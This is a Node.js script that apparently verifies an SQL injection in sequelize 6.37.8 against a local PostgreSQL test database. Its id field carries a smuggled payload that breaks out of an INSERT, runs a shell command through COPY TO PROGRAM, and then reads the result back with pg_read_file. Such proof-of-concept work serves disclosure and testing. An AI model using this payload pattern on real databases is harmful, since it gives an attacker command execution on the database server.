import { existsSync } from "node:fs";
import { createRequire } from "node:module";
import { join } from "node:path";

const reproDir = process.env.SEQUELIZE_REPRO_DIR;
if (!reproDir || !existsSync(join(reproDir, "node_modules/sequelize/package.json"))) {
  console.error("Set SEQUELIZE_REPRO_DIR to an install containing sequelize@6.37.8, pg and mysql2");
  process.exit(1);
}
const require = createRequire(join(reproDir, "package.json"));
const { Client } = require("pg");
const { Sequelize, DataTypes } = require("sequelize");
const version = require("sequelize/package.json").version;

const port = Number(process.env.PGPORT ?? "55499");
const admin = new Client({
  host: "127.0.0.1",
  port,
  user: "postgres",
  password: "postgres",
  database: "postgres",
});
await admin.connect();
await admin.query("DROP DATABASE IF EXISTS seq_verify");
await admin.query("CREATE DATABASE seq_verify");
await admin.end();

const sequelize = new Sequelize("seq_verify", "postgres", "postgres", {
  host: "127.0.0.1",
  port,
  dialect: "postgres",
  logging: false,
});
try {
  const User = sequelize.define(
    "User",
    {
      id: { type: DataTypes.INTEGER, primaryKey: true, autoIncrement: true },
      name: DataTypes.STRING,
    },
    { timestamps: false },
  );
  await User.sync({ force: true });
  const payloadId = "1, 'injected'); COPY (SELECT '') TO PROGRAM 'id > /tmp/seq_verify_proof'; --";
  await User.bulkCreate([{ id: payloadId, name: "ignored" }]);
  const [rows] = await sequelize.query("SELECT pg_read_file('/tmp/seq_verify_proof') AS proof");
  console.log(`sequelize=${version}`);
  console.log(`proof=${JSON.stringify(rows)}`);
} finally {
  await sequelize.close();
}
